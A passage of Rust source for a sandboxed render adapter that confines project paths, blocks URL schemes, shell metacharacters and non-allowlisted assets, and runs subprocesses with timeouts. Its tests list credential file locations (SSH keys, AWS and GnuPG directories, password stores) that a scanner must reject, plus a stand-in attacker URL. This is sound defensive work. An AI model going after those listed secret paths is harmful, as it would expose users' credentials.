fn toolchain_root_from_exe(exe_path: &Path) -> Option<PathBuf> {
    let norm = normalize_lexical_path(exe_path);
    if is_system_ro_covered(&norm) {
        return None;
    }
    let parent = norm.parent()?;
    let candidate = if parent.file_name().and_then(std::ffi::OsStr::to_str) == Some("bin") {
        match parent.parent() {
            Some(grand) if !is_broad_sensitive_root(grand) => grand,
            _ => parent,
        }
    } else {
        parent
    };
    if is_system_ro_covered(candidate) || is_broad_sensitive_root(candidate) {
        return None;
    }
    Some(candidate.to_path_buf())
}

fn pyvenv_cfg_toolchain_root(venv_dir: &Path) -> Option<PathBuf> {
    let cfg_path = venv_dir.join("pyvenv.cfg");
    if !cfg_path.is_file() {
        return None;
    }
    let content = read_file_bounded_lossy(&cfg_path, MAX_PYVENV_CFG_BYTES).ok()?;
    for line in content.lines() {
        let Some((key, value)) = line.split_once('=') else {
            continue;
        };
        if !key.trim().eq_ignore_ascii_case("home") {
            continue;
        }
        let home_dir = normalize_lexical_path(Path::new(value.trim()));
        if !home_dir.is_absolute() || !home_dir.exists() || is_system_ro_covered(&home_dir) {
            return None;
        }
        let candidate = if home_dir.file_name().and_then(std::ffi::OsStr::to_str) == Some("bin") {
            match home_dir.parent() {
                Some(parent) if !is_broad_sensitive_root(parent) => parent.to_path_buf(),
                _ => home_dir,
            }
        } else {
            home_dir
        };
        if is_system_ro_covered(&candidate) || is_broad_sensitive_root(&candidate) {
            return None;
        }
        return Some(candidate);
    }
    None
}

fn home_alias_counterpart(path: &Path) -> Option<PathBuf> {
    let home_is_symlink =
        std::fs::symlink_metadata("/home").is_ok_and(|m| m.file_type().is_symlink());
    if !home_is_symlink {
        return None;
    }
    let counterpart = if let Ok(rest) = path.strip_prefix("/home") {
        Path::new("/var/home").join(rest)
    } else if let Ok(rest) = path.strip_prefix("/var/home") {
        Path::new("/home").join(rest)
    } else {
        return None;
    };
    (counterpart.exists() && !is_broad_sensitive_root(&counterpart)).then_some(counterpart)
}

/// Resolves the specific read-only Python toolchain directories outside `/usr` required by
/// `py_path` (symlink hops, canonicalized `CPython` installation root, `pyvenv.cfg` `home`, and
/// `/home` vs `/var/home` alias symmetry) without ever binding `$HOME` or `~/.local/share`.
fn collect_python_toolchain_ro_binds(venv_dir: &Path, py_path: &Path) -> Vec<PathBuf> {
    let canon_venv = std::fs::canonicalize(venv_dir).ok();
    let mut raw_candidates: Vec<PathBuf> = Vec::new();
    let mut push_safe = |candidate: PathBuf| {
        let norm = normalize_lexical_path(&candidate);
        if !norm.is_absolute()
            || !norm.exists()
            || is_system_ro_covered(&norm)
            || is_broad_sensitive_root(&norm)
            || norm == venv_dir
            || canon_venv.as_deref() == Some(norm.as_path())
        {
            return;
        }
        if !raw_candidates.contains(&norm) {
            raw_candidates.push(norm);
        }
    };

    for prefix in runtime_prefixes_for_binary(py_path) {
        let norm = normalize_lexical_path(&prefix);
        if !is_broad_sensitive_root(&norm) {
            push_safe(norm);
        }
    }
    if let Ok(canon_py) = std::fs::canonicalize(py_path)
        && let Some(root) = toolchain_root_from_exe(&canon_py)
    {
        push_safe(root);
    }
    if let Some(cfg_root) = pyvenv_cfg_toolchain_root(venv_dir) {
        push_safe(cfg_root);
    }

    let mut out = Vec::new();
    for candidate in raw_candidates {
        if !out.contains(&candidate) {
            out.push(candidate.clone());
        }
        if let Some(alias) = home_alias_counterpart(&candidate)
            && !out.contains(&alias)
        {
            out.push(alias);
        }
    }
    out
}

fn should_push_ro_bind(existing: &[PathBuf], candidate: &Path) -> bool {
    if existing.iter().any(|p| p == candidate) {
        return false;
    }
    // `sandboxed_command` automatically emits both `bind` and `canonicalize(bind)` when a bind is
    // a symlink; skip adding the bare canonical target redundantly when an existing alias covers it.
    if let Ok(cand_canon) = std::fs::canonicalize(candidate)
        && cand_canon == candidate
        && existing
            .iter()
            .any(|p| std::fs::canonicalize(p).ok().as_deref() == Some(cand_canon.as_path()))
    {
        return false;
    }
    true
}

fn validate_grammar_id(grammar_id: &str) -> Result<(), CodeFilmError> {
    if HUASHU_EXPLAINER_GRAMMARS.iter().any(|g| g.id == grammar_id)
        || CANVAS_GRAMMAR_SPECS.iter().any(|&(id, ..)| id == grammar_id)
    {
        return Ok(());
    }
    Err(CodeFilmError::SandboxRejected(format!(
        "unknown huashu explainer grammar id: {grammar_id}"
    )))
}

pub(crate) fn has_url_scheme(lower: &str) -> bool {
    [
        "http://",
        "https://",
        "file://",
        "ftp://",
        "javascript:",
        "data:",
        "rtsp://",
        "rtmp://",
    ]
    .iter()
    .any(|prefix| lower.starts_with(prefix))
}

pub(crate) fn has_shell_metacharacters(raw: &str) -> bool {
    raw.chars()
        .any(|c| matches!(c, ';' | '|' | '&' | '$' | '`' | '\n' | '\r' | '\0'))
}

pub(crate) fn reject_ancestor_symlinks(path: &Path) -> Result<(), CodeFilmError> {
    let mut prefix = PathBuf::new();
    for comp in path.components() {
        prefix.push(comp);
        if matches!(
            comp,
            Component::RootDir | Component::Prefix(_) | Component::CurDir
        ) {
            continue;
        }
        if OS_SYSTEM_SYMLINK_PREFIXES
            .iter()
            .any(|sys| prefix == Path::new(sys))
        {
            continue;
        }
        if let Ok(meta) = std::fs::symlink_metadata(&prefix)
            && meta.file_type().is_symlink()
        {
            return Err(CodeFilmError::SandboxRejected(format!(
                "symlink asset or ancestor rejected: {}",
                prefix.display()
            )));
        }
    }
    Ok(())
}

fn validate_asset_path_rules(path: &Path) -> Result<(), CodeFilmError> {
    let Some(raw) = path.to_str() else {
        return Err(CodeFilmError::SandboxRejected(format!(
            "non-UTF-8 asset path rejected: {}",
            path.display()
        )));
    };
    let normalized = raw.replace('\\', "/").to_ascii_lowercase();

    let segments: Vec<&str> = normalized.split('/').filter(|s| !s.is_empty()).collect();
    for pair in segments.windows(2) {
        if pair[0] == "assets" && pair[1] == "characters" {
            return Err(CodeFilmError::SandboxRejected(format!(
                "non-MIT Huashu demo asset directory 'assets/characters/' is blocked: {}",
                path.display()
            )));
        }
    }

    for &segment in &segments {
        if BLOCKED_ASSET_SEGMENTS.contains(&segment) {
            return Err(CodeFilmError::SandboxRejected(format!(
                "non-MIT or restricted asset directory '{segment}' is blocked: {}",
                path.display()
            )));
        }
        if segment.starts_with("clawd-") {
            return Err(CodeFilmError::SandboxRejected(format!(
                "non-MIT demo asset '{segment}' is blocked: {}",
                path.display()
            )));
        }
    }

    for blocked in BLOCKED_ASSET_SUBSTRINGS {
        if normalized.contains(blocked) {
            return Err(CodeFilmError::SandboxRejected(format!(
                "non-MIT character template or restricted asset marker '{blocked}' is blocked: {}",
                path.display()
            )));
        }
    }

    if let Some(ext) = path.extension().and_then(std::ffi::OsStr::to_str) {
        let ext_lower = ext.to_ascii_lowercase();
        if BLOCKED_PROPRIETARY_EXTENSIONS.contains(&ext_lower.as_str()) {
            return Err(CodeFilmError::SandboxRejected(format!(
                "proprietary source asset extension '.{ext_lower}' is blocked: {}",
                path.display()
            )));
        }
        if FONT_EXTENSIONS.contains(&ext_lower.as_str()) {
            let stem = path
                .file_stem()
                .and_then(std::ffi::OsStr::to_str)
                .unwrap_or("")
                .to_ascii_lowercase();
            if !is_allowlisted_open_font_stem(&stem) {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "font '{}' is not on the MIT/OFL/Apache-2.0 allowlist",
                    path.display()
                )));
            }
        }
    }

    Ok(())
}

fn is_valid_font_suffix_token(token: &str) -> bool {
    if token.is_empty() {
        return false;
    }
    if ALLOWED_FONT_SUFFIX_TOKENS.contains(&token) {
        return true;
    }
    if token.len() == 3
        && token.bytes().all(|b| b.is_ascii_digit())
        && let Ok(weight) = token.parse::<u16>()
        && (100..=900).contains(&weight)
    {
        return true;
    }
    if let Some(ver) = token.strip_prefix('v')
        && !ver.is_empty()
        && ver.len() <= 4
        && ver.bytes().all(|b| b.is_ascii_digit())
    {
        return true;
    }
    false
}

fn is_allowlisted_open_font_stem(lower_stem: &str) -> bool {
    if lower_stem.is_empty() {
        return false;
    }
    for &allowed in ALLOWED_OPEN_FONT_STEMS {
        let Some(rest) = lower_stem.strip_prefix(allowed) else {
            continue;
        };
        if rest.is_empty() {
            return true;
        }
        let Some(suffix) = rest.strip_prefix(['-', '_', ' ']) else {
            continue;
        };
        if !suffix.is_empty() && suffix.split(['-', '_', ' ']).all(is_valid_font_suffix_token) {
            return true;
        }
    }
    false
}

/// Validates that `candidate` stays strictly confined inside `project_root` using
/// `ConfinedPath::new`, rejecting URLs, shell metacharacters, `..` traversal, and symlinks even
/// for not-yet-created nested subdirectories.
pub(crate) fn confine_project_path(
    project_root: &Path,
    candidate: &Path,
) -> Result<PathBuf, CodeFilmError> {
    let raw = candidate.to_string_lossy();
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(CodeFilmError::SandboxRejected(
            "project path must not be empty".to_owned(),
        ));
    }
    if has_url_scheme(&trimmed.to_ascii_lowercase()) {
        return Err(CodeFilmError::UrlBlocked(trimmed.to_owned()));
    }
    if has_shell_metacharacters(trimmed) {
        return Err(CodeFilmError::SandboxRejected(format!(
            "shell metacharacters rejected in path: {trimmed}"
        )));
    }
    let mut has_components = false;
    let mut only_cur_dir = true;
    for comp in candidate.components() {
        has_components = true;
        match comp {
            Component::ParentDir => {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "path traversal rejected: {}",
                    candidate.display()
                )));
            }
            Component::CurDir => {}
            _ => {
                only_cur_dir = false;
            }
        }
    }
    let root_meta = std::fs::symlink_metadata(project_root)?;
    if root_meta.file_type().is_symlink() || !root_meta.is_dir() {
        return Err(CodeFilmError::SandboxRejected(format!(
            "project_root must be a regular directory: {}",
            project_root.display()
        )));
    }
    let canonical_root = std::fs::canonicalize(project_root)?;

    if has_components && only_cur_dir {
        reject_ancestor_symlinks(project_root)?;
        return Ok(canonical_root);
    }

    if candidate.is_absolute() {
        let rel = strip_canonical_project_root_prefix(&canonical_root, candidate)?;
        if rel.as_os_str().is_empty() {
            return Ok(canonical_root);
        }
        return confine_nested_relative(&canonical_root, &rel);
    }

    confine_nested_relative(&canonical_root, candidate)
}

/// Strips the prefix of an absolute `candidate` path that resolves to `canonical_root` (including
/// through OS or root mount aliases such as Fedora Atomic's `/home -> /var/home`), while rejecting
/// paths that escape `canonical_root` or alias `project_root` itself via a leaf symlink.
fn strip_canonical_project_root_prefix(
    canonical_root: &Path,
    candidate: &Path,
) -> Result<PathBuf, CodeFilmError> {
    if let Ok(rel) = candidate.strip_prefix(canonical_root) {
        return Ok(rel.to_path_buf());
    }

    let comps: Vec<Component<'_>> = candidate.components().collect();
    let mut prefix = PathBuf::new();
    for (idx, comp) in comps.iter().enumerate() {
        prefix.push(comp);
        if matches!(
            comp,
            Component::RootDir | Component::Prefix(_) | Component::CurDir
        ) {
            continue;
        }
        let Ok(meta) = std::fs::symlink_metadata(&prefix) else {
            break;
        };
        if meta.file_type().is_symlink() {
            continue;
        }
        if let Ok(canon_prefix) = std::fs::canonicalize(&prefix)
            && canon_prefix == canonical_root
        {
            let mut rel = PathBuf::new();
            for tail_comp in &comps[idx + 1..] {
                rel.push(tail_comp);
            }
            return Ok(rel);
        }
    }

    Err(CodeFilmError::SandboxRejected(format!(
        "absolute path escapes project_root: {}",
        candidate.display()
    )))
}

fn confine_nested_relative(project_root: &Path, rel: &Path) -> Result<PathBuf, CodeFilmError> {
    let mut normal_segments = Vec::new();
    for comp in rel.components() {
        match comp {
            Component::Normal(seg) => normal_segments.push(seg.to_os_string()),
            Component::CurDir => {}
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(CodeFilmError::SandboxRejected(format!(
                    "disallowed path component in relative path: {}",
                    rel.display()
                )));
            }
        }
    }
    if normal_segments.is_empty() {
        return Err(CodeFilmError::SandboxRejected(
            "relative path resolved to empty".to_owned(),
        ));
    }

    let mut prefix = PathBuf::new();
    let mut split_idx = 0usize;
    for (idx, seg) in normal_segments.iter().enumerate() {
        let next = prefix.join(seg);
        let full = project_root.join(&next);
        if let Ok(meta) = std::fs::symlink_metadata(&full)
            && meta.file_type().is_symlink()
        {
            return Err(CodeFilmError::SandboxRejected(format!(
                "symlink segment rejected: {}",
                full.display()
            )));
        }
        prefix = next;
        split_idx = idx + 1;
        if !full.exists() {
            break;
        }
    }

    let confined_prefix = ConfinedPath::new(project_root, &prefix)?;
    let mut resolved = confined_prefix.as_path().to_path_buf();
    for seg in &normal_segments[split_idx..] {
        resolved.push(seg);
    }
    Ok(resolved)
}

fn run_bounded_render(cmd: &mut Command, timeout: Duration) -> Result<String, CodeFilmError> {
    let out = spawn_and_wait_bounded(cmd, timeout)?;
    if !out.status.success() {
        let stderr = String::from_utf8_lossy(&out.stderr).trim().to_owned();
        let stdout = String::from_utf8_lossy(&out.stdout).trim().to_owned();
        let detail = if stderr.is_empty() { stdout } else { stderr };
        return Err(CodeFilmError::RenderFailed(format!(
            "huashu sandboxed render exited with {}: {detail}",
            out.status
        )));
    }
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}

pub(crate) fn run_bounded_output(
    cmd: &mut Command,
    timeout: Duration,
    label: &str,
) -> Result<HuashuCommandOutput, CodeFilmError> {
    let out = spawn_and_wait_bounded_labeled(cmd, timeout, label)?;
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
    let parsed_json = parse_json_lenient(&stdout);
    let exit_code = out.status.code().unwrap_or(-1);
    Ok(HuashuCommandOutput {
        ok: out.status.success(),
        exit_code,
        stdout,
        stderr,
        parsed_json,
        command_label: label.to_owned(),
    })
}

fn parse_json_lenient(stdout: &str) -> Option<serde_json::Value> {
    let trimmed = stdout.trim();
    if trimmed.is_empty() {
        return None;
    }
    if let Ok(val) = serde_json::from_str(trimmed) {
        return Some(val);
    }
    // Fallback when a CLI prints a status line before a JSON object or array.
    let first_obj = trimmed.find('{');
    let first_arr = trimmed.find('[');
    let start = match (first_obj, first_arr) {
        (Some(a), Some(b)) => a.min(b),
        (Some(a), None) => a,
        (None, Some(b)) => b,
        (None, None) => return None,
    };
    serde_json::from_str(&trimmed[start..]).ok()
}

pub(crate) const MAX_CAPTURED_OUTPUT_BYTES: usize = 8 * 1024 * 1024;

pub(crate) fn drain_pipe_bounded<R: std::io::Read>(mut reader: R, max_bytes: usize) -> Vec<u8> {
    let mut captured = Vec::new();
    let mut chunk = [0u8; 8192];
    loop {
        match reader.read(&mut chunk) {
            Ok(0) | Err(_) => break,
            Ok(n) => {
                if captured.len() < max_bytes {
                    let remaining = max_bytes - captured.len();
                    let take = n.min(remaining);
                    captured.extend_from_slice(&chunk[..take]);
                }
            }
        }
    }
    captured
}

pub(crate) fn spawn_and_wait_bounded(
    cmd: &mut Command,
    timeout: Duration,
) -> Result<Output, CodeFilmError> {
    spawn_and_wait_bounded_labeled(cmd, timeout, "huashu command")
}

pub(crate) fn kill_child_process_tree(child: &mut std::process::Child, in_own_pgroup: bool) {
    if in_own_pgroup {
        vh_core::proc::kill_process_group_and_reap(child);
        return;
    }
    let _ = child.kill();
    let _ = child.wait();
}

pub(crate) fn spawn_and_wait_bounded_labeled(
    cmd: &mut Command,
    timeout: Duration,
    label: &str,
) -> Result<Output, CodeFilmError> {
    spawn_and_wait_bounded_cancelable(cmd, timeout, label, None)
}

pub(crate) fn spawn_and_wait_bounded_cancelable(
    cmd: &mut Command,
    timeout: Duration,
    label: &str,
    cancel: Option<&std::sync::atomic::AtomicBool>,
) -> Result<Output, CodeFilmError> {
    // Do not set `process_group(0)` on `bwrap` because `bwrap --new-session` calls `setsid()`,
    // which returns EPERM if the child is already a process group leader (`bwrap` already runs
    // `--unshare-pid --die-with-parent`, so killing `bwrap` tears down its entire PID namespace).
    let is_bwrap = Path::new(cmd.get_program())
        .file_name()
        .is_some_and(|n| n == std::ffi::OsStr::new("bwrap"));
    let use_pgroup = cfg!(unix) && !is_bwrap;
    #[cfg(unix)]
    if use_pgroup {
        use std::os::unix::process::CommandExt as _;
        cmd.process_group(0);
    }

    let mut child = cmd
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()?;

    let child_stdout = child.stdout.take();
    let child_stderr = child.stderr.take();

    let stdout_handle = std::thread::spawn(move || {
        child_stdout
            .map(|out| drain_pipe_bounded(out, MAX_CAPTURED_OUTPUT_BYTES))
            .unwrap_or_default()
    });
    let stderr_handle = std::thread::spawn(move || {
        child_stderr
            .map(|err| drain_pipe_bounded(err, MAX_CAPTURED_OUTPUT_BYTES))
            .unwrap_or_default()
    });

    let start = Instant::now();
    let status = loop {
        // Keep the process group killable if a descendant inherited an output pipe.
        if stdout_handle.is_finished() && stderr_handle.is_finished() {
            match child.try_wait() {
                Ok(Some(status)) => break status,
                Ok(None) => {}
                Err(err) => {
                    kill_child_process_tree(&mut child, use_pgroup);
                    // Detach reader threads so a lingering grandchild holding a pipe FD cannot hang
                    // the caller after the direct child is terminated.
                    drop(stdout_handle);
                    drop(stderr_handle);
                    return Err(CodeFilmError::Io(err));
                }
            }
        }
        if cancel.is_some_and(|flag| flag.load(std::sync::atomic::Ordering::Relaxed)) {
            kill_child_process_tree(&mut child, use_pgroup);
            drop(stdout_handle);
            drop(stderr_handle);
            return Err(CodeFilmError::RenderFailed(format!("{label} cancelled")));
        }
        if start.elapsed() >= timeout {
            kill_child_process_tree(&mut child, use_pgroup);
            // Detach reader threads on timeout so grandchildren holding open pipes never block
            // the caller indefinitely.
            drop(stdout_handle);
            drop(stderr_handle);
            return Err(CodeFilmError::RenderFailed(format!(
                "{label} timed out after {}s",
                timeout.as_secs()
            )));
        }
        std::thread::sleep(Duration::from_millis(25));
    };

    let stdout = stdout_handle.join().unwrap_or_default();
    let stderr = stderr_handle.join().unwrap_or_default();
    Ok(Output {
        status,
        stdout,
        stderr,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::BTreeSet;

    #[test]
    fn secret_paths_in_render_sources() {
        let tmp = tempfile::tempdir().unwrap();
        let scene = tmp.path().join("scene.html");
        for name in [
            ".env.local",
            ".ssh/id",
            ".gnupg",
            ".aws",
            ".config/gcloud",
            "keyrings",
            ".password-store",
            "a.AGE",
            "db.kdbx",
        ] {
            std::fs::write(&scene, format!("<p>{name}</p>")).unwrap();
            assert!(
                matches!(
                    scan_single_file_camel(&scene, tmp.path()),
                    Err(CodeFilmError::SandboxRejected(_))
                ),
                "{name}"
            );
            assert!(
                !crate::sandbox::scan_untrusted_source_tree(tmp.path())
                    .unwrap()
                    .clean,
                "{name}"
            );
        }
        std::fs::write(&scene, "<p>.agents .envelope</p>").unwrap();
        scan_single_file_camel(&scene, tmp.path()).unwrap();
        assert!(
            crate::sandbox::scan_untrusted_source_tree(tmp.path())
                .unwrap()
                .clean
        );
    }

    #[test]
    fn configured_secret_paths_in_render_sources_and_binds() {
        // Isolate process-wide configuration from other parallel tests.
        if std::env::var_os("CLIPNIC_TEST_PRIVATE_ROOT").is_none() {
            let tmp = tempfile::tempdir().unwrap();
            let private = tmp.path().join("private");
            let status = std::process::Command::new(std::env::current_exe().unwrap())
                .args([
                    "--exact",
                    "huashu::tests::configured_secret_paths_in_render_sources_and_binds",
                ])
                .env("CLIPNIC_TEST_PRIVATE_ROOT", tmp.path())
                .env(
                    "CLIPNIC_SECRET_PATHS",
                    format!(": my-store ::{}:", private.display()),
                )
                .status()
                .unwrap();
            assert!(status.success());
            return;
        }
        let tmp = tempfile::tempdir().unwrap();
        let scene = tmp.path().join("scene.html");
        std::fs::write(&scene, "<p>MY-STORE.enc</p>").unwrap();
        assert!(matches!(
            scan_single_file_camel(&scene, tmp.path()),
            Err(CodeFilmError::SandboxRejected(_))
        ));
        let report = crate::sandbox::scan_untrusted_source_tree(tmp.path()).unwrap();
        assert!(!report.clean);
        assert!(
            !format!("{report:?}")
                .to_ascii_lowercase()
                .contains("my-store")
        );
        let parent = PathBuf::from(std::env::var_os("CLIPNIC_TEST_PRIVATE_ROOT").unwrap());
        for bind in [parent, tmp.path().join("my-store.enc")] {
            let cfg = crate::sandbox::OfflineBwrapConfig {
                workdir: tmp.path(),
                rw_binds: vec![bind],
                program: "true",
                ro_binds: vec![],
                ro_bind_to: Vec::new(),
                extra_path_dirs: vec![],
                extra_env: vec![],
            };
            assert!(crate::sandbox::offline_bwrap_command_with_bin(None, &cfg).is_err());
        }
    }

    #[test]
    fn w1r2_socket_dependency() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let file = tmp.path().join("scene.py");
        std::fs::write(&file, "s = '/tmp/vh-1234567890abcdef.sock'").expect("write");
        assert!(matches!(
            scan_single_file_camel(&file, tmp.path()),
            Err(CodeFilmError::SandboxRejected(_))
        ));
    }

    #[test]
    fn default_adapter_targets_unified_huashu_suite_venv() {
        let adapter = HuashuAdapter::default();
        assert!(
            adapter.venv_dir.ends_with(Path::new("venvs/huashu-suite")),
            "expected unified huashu-suite venv, got {}",
            adapter.venv_dir.display()
        );
        assert!(
            !adapter
                .venv_dir
                .ends_with(Path::new("venvs/huashu-art-motion")),
            "legacy venv fallback must not be used: {}",
            adapter.venv_dir.display()
        );
    }

    #[test]
    fn all_nine_explainer_grammars_exist_with_unique_ids_and_names() {
        assert_eq!(HUASHU_EXPLAINER_GRAMMARS.len(), 9);
        let expected: &[(&str, &str)] = &[
            ("kurzgesagt", "Kurzgesagt"),
            ("vox", "Vox"),
            ("three-blue-one-brown", "3Blue1Brown"),
            ("whiteboard", "Whiteboard"),
            ("kinetic-type", "Kinetic Type"),
            ("keynote-ui", "Keynote UI"),
            ("finance-chart", "Finance Chart"),
            ("documentary-timeline", "Documentary Timeline"),
            ("procedural-diagram", "Procedural Diagram"),
        ];

        let mut seen_ids = BTreeSet::new();
        for &(id, name) in expected {
            let found = HUASHU_EXPLAINER_GRAMMARS
                .iter()
                .find(|g| g.id == id)
                .unwrap_or_else(|| panic!("missing grammar {id}"));
            assert_eq!(found.name, name);
            assert!(seen_ids.insert(found.id), "duplicate grammar id {id}");
        }
        assert_eq!(seen_ids.len(), 9);

        let adapter = HuashuAdapter::default();
        assert_eq!(adapter.list_grammars(None).len(), 9);
        let filtered = adapter.list_grammars(Some("3blue1brown"));
        assert_eq!(filtered.len(), 1);
        assert_eq!(filtered[0].id, "three-blue-one-brown");
    }

    #[test]
    fn all_53_styles_and_8_canvas_grammars_discover_and_filter() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let adapter = HuashuAdapter::with_paths(
            tmp.path().join("missing-engine"),
            tmp.path().join("missing-venv"),
            tmp.path().join("missing-cache"),
        );

        let styles = adapter.list_styles(None);
        assert_eq!(styles.len(), 53);
        assert!(styles.iter().any(|s| s.id == "01_cave"));
        assert!(styles.iter().any(|s| s.id == "09_postimp"));
        assert!(styles.iter().any(|s| s.id == "55_dunhuang"));
        assert!(!styles.iter().any(|s| s.has_scene_impl));

        let filtered = adapter.list_styles(Some("dunhuang"));
        assert_eq!(filtered.len(), 2);

        let grammars = adapter.list_canvas_grammars(None);
        assert_eq!(grammars.len(), 8);
        for id in [
            "t1_3b1b",
            "t2_keynote_ui",
            "t3_finance_chart",
            "y1_kurzgesagt",
            "y2_vox",
            "y3_whiteboard",
            "y4_storytime",
            "y5_kinetic_type",
        ] {
            assert!(
                grammars.iter().any(|g| g.id == id),
                "missing canvas grammar {id}"
            );
        }
        assert_eq!(adapter.list_canvas_grammars(Some("y2_vox")).len(), 1);

        // Dynamic engine hydration from references/style-recipes/*.md and scripts/engine/scenes/*.js.
        let engine = tmp.path().join("engine");
        std::fs::create_dir_all(engine.join("references/style-recipes")).expect("recipes dir");
        std::fs::create_dir_all(engine.join("scripts/engine/scenes")).expect("scenes dir");
        std::fs::write(
            engine.join("references/style-recipes/09_postimp.md"),
            "# Van Gogh Starry Brush\n",
        )
        .expect("write recipe");
        std::fs::write(
            engine.join("scripts/engine/scenes/09_postimp.js"),
            "// scene",
        )
        .expect("write scene");

        let hydrated = HuashuAdapter::with_paths(
            engine,
            tmp.path().join("missing-venv"),
            tmp.path().join("missing-cache"),
        );
        let post = hydrated
            .list_styles(Some("09_postimp"))
            .into_iter()
            .next()
            .expect("hydrated 09_postimp");
        assert_eq!(post.name, "Van Gogh Starry Brush");
        assert!(post.has_scene_impl);
        assert!(post.recipe_path.is_some());
        assert!(post.scene_path.is_some());
    }

    #[test]
    fn art_recipes_cover_all_three_families_including_09_postimp_and_filter() {
        assert!(HUASHU_ART_RECIPES.len() >= 12);
        let postimp = HUASHU_ART_RECIPES
            .iter()
            .find(|r| r.id == "09_postimp")
            .expect("09_postimp recipe must exist");
        assert_eq!(postimp.family, HuashuArtFamily::PainterlyFineArt);
        assert!(postimp.mit_safe);

        let mut families = BTreeSet::new();
        let mut ids = BTreeSet::new();
        for recipe in HUASHU_ART_RECIPES {
            assert!(recipe.mit_safe);
            assert!(ids.insert(recipe.id), "duplicate recipe id {}", recipe.id);
            families.insert(recipe.family.as_str());
        }
        assert!(families.contains("painterly-fine-art"));
        assert!(families.contains("graphic-modernist"));
        assert!(families.contains("digital-retro"));

        let adapter = HuashuAdapter::default();
        let retro = adapter.list_recipes(Some("digital-retro"));
        assert!(retro.len() >= 3);
        let post_hits = adapter.list_recipes(Some("POSTIMP"));
        assert_eq!(post_hits.len(), 1);
        assert_eq!(post_hits[0].id, "09_postimp");
    }

    #[test]
    fn asset_allowlist_blocks_non_mit_templates_demo_exclusions_and_commercial_fonts() {
        let adapter = HuashuAdapter::default();

        for bad in [
            "assets/characters/hero.svg",
            "assets/clawd-walk.gif",
            "demos/_shared/hero/frame01.png",
            "demos/long_scroll/frames/001.png",
            "scripts/rig_huashu.js",
            "scripts/strokes.js",
            "templates/mascot_rig.json",
            "assets/avatars/speaker.png",
            "packs/non-mit/bundle.json",
            "source/layer.psd",
            "fonts/CommercialSans.otf",
            "fonts/InteractivePro.ttf",
            "../escape.ttf",
            "https://evil.invalid/font.woff2",
        ] {
            assert!(
                adapter.validate_asset_allowlist(Path::new(bad)).is_err(),
                "expected blocked asset: {bad}"
            );
        }

        for ok in [
            "fonts/Inter-Regular.ttf",
            "fonts/Onest-Medium.woff2",
            "fonts/JetBrainsMono-Bold.ttf",
            "fonts/Space-Grotesk-SemiBold.otf",
            "scenes/chart.svg",
            "diagrams/architecture.json",
        ] {
            assert!(
                adapter.validate_asset_allowlist(Path::new(ok)).is_ok(),
                "expected allowed asset: {ok}"
            );
        }
    }

    #[test]
    fn cloud_script_koubo_is_blocked_without_explicit_opt_in() {
        let adapter = HuashuAdapter::default();
        assert!(adapter.guard_cloud_script("scripts/koubo.py", false).is_err());
        assert!(adapter.guard_cloud_script("koubo.py", false).is_err());
        assert!(adapter.guard_cloud_script("scripts/koubo.py", true).is_ok());
        assert!(adapter.guard_cloud_script("scripts/qa.py", false).is_ok());
    }

    #[test]
    fn render_args_target_real_engine_render_py_and_enforce_confinement() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let adapter = HuashuAdapter::with_paths(
            tmp.path().join("engine"),
            tmp.path().join("venv"),
            tmp.path().join("pw-cache"),
        );

        let stills_args = adapter
            .build_render_stills_args(
                tmp.path(),
                Path::new("spec.json"),
                Path::new("stills"),
                "09_postimp",
            )
            .expect("valid stills args");
        assert!(stills_args[0].ends_with("scripts/engine/render.py"));
        assert!(stills_args.iter().any(|a| a == "--spec"));
        assert!(stills_args.iter().any(|a| a == "--out"));
        assert!(stills_args.iter().any(|a| a == "--stills"));
        assert!(stills_args.iter().any(|a| a == DEFAULT_STILLS_CSV));
        assert!(stills_args.iter().any(|a| a.ends_with("spec.json")));

        let spec_args = adapter
            .build_render_spec_args(
                tmp.path(),
                Path::new("nested/spec.json"),
                Path::new("renders/demo.mp4"),
                "55_dunhuang",
                Some("y2_vox"),
            )
            .expect("valid spec args");
        assert!(spec_args[0].ends_with("scripts/engine/render.py"));
        assert!(spec_args.iter().any(|a| a == "--out"));
        assert!(spec_args.iter().any(|a| a.ends_with("renders/demo.mp4")));

        // Alpha ProRes .mov allowed when alpha=true.
        let alpha_args = adapter
            .build_render_spec_options_args(
                tmp.path(),
                Some(Path::new("spec.json")),
                Path::new("renders/overlay.mov"),
                &HuashuRenderSpecOptions {
                    alpha: true,
                    fps: Some(60),
                    width: Some(1080),
                    height: Some(1920),
                    ..Default::default()
                },
            )
            .expect("alpha mov allowed");
        assert!(alpha_args.iter().any(|a| a == "--alpha"));
        assert!(alpha_args.iter().any(|a| a == "60"));

        // Audit args.
        let audit_args = adapter
            .build_audit_spec_args(
                tmp.path(),
                Path::new("spec.json"),
                Some(Path::new("qa/audit.json")),
            )
            .expect("audit args");
        assert!(audit_args[0].ends_with("scripts/engine/render.py"));
        assert!(audit_args.iter().any(|a| a == "--audit"));

        // Traversal rejected.
        assert!(
            adapter
                .build_render_spec_args(
                    tmp.path(),
                    Path::new("spec.json"),
                    Path::new("../outside.mp4"),
                    "09_postimp",
                    None,
                )
                .is_err()
        );
        assert!(
            adapter
                .build_render_stills_args(
                    tmp.path(),
                    Path::new("../escape.json"),
                    Path::new("stills"),
                    "09_postimp",
                )
                .is_err()
        );

        // Invalid recipe/style ID rejected.
        assert!(
            adapter
                .build_render_stills_args(
                    tmp.path(),
                    Path::new("spec.json"),
                    Path::new("stills"),
                    "99_nonexistent",
                )
                .is_err()
        );

        // Invalid grammar ID rejected.
        assert!(
            adapter
                .build_render_spec_args(
                    tmp.path(),
                    Path::new("spec.json"),
                    Path::new("out.mp4"),
                    "09_postimp",
                    Some("unknown-grammar"),
                )
                .is_err()
        );

        // Non-.mp4 output rejected without alpha.
        assert!(
            adapter
                .build_render_spec_args(
                    tmp.path(),
                    Path::new("spec.json"),
                    Path::new("out.mov"),
                    "09_postimp",
                    None,
                )
                .is_err()
        );
    }

    #[test]
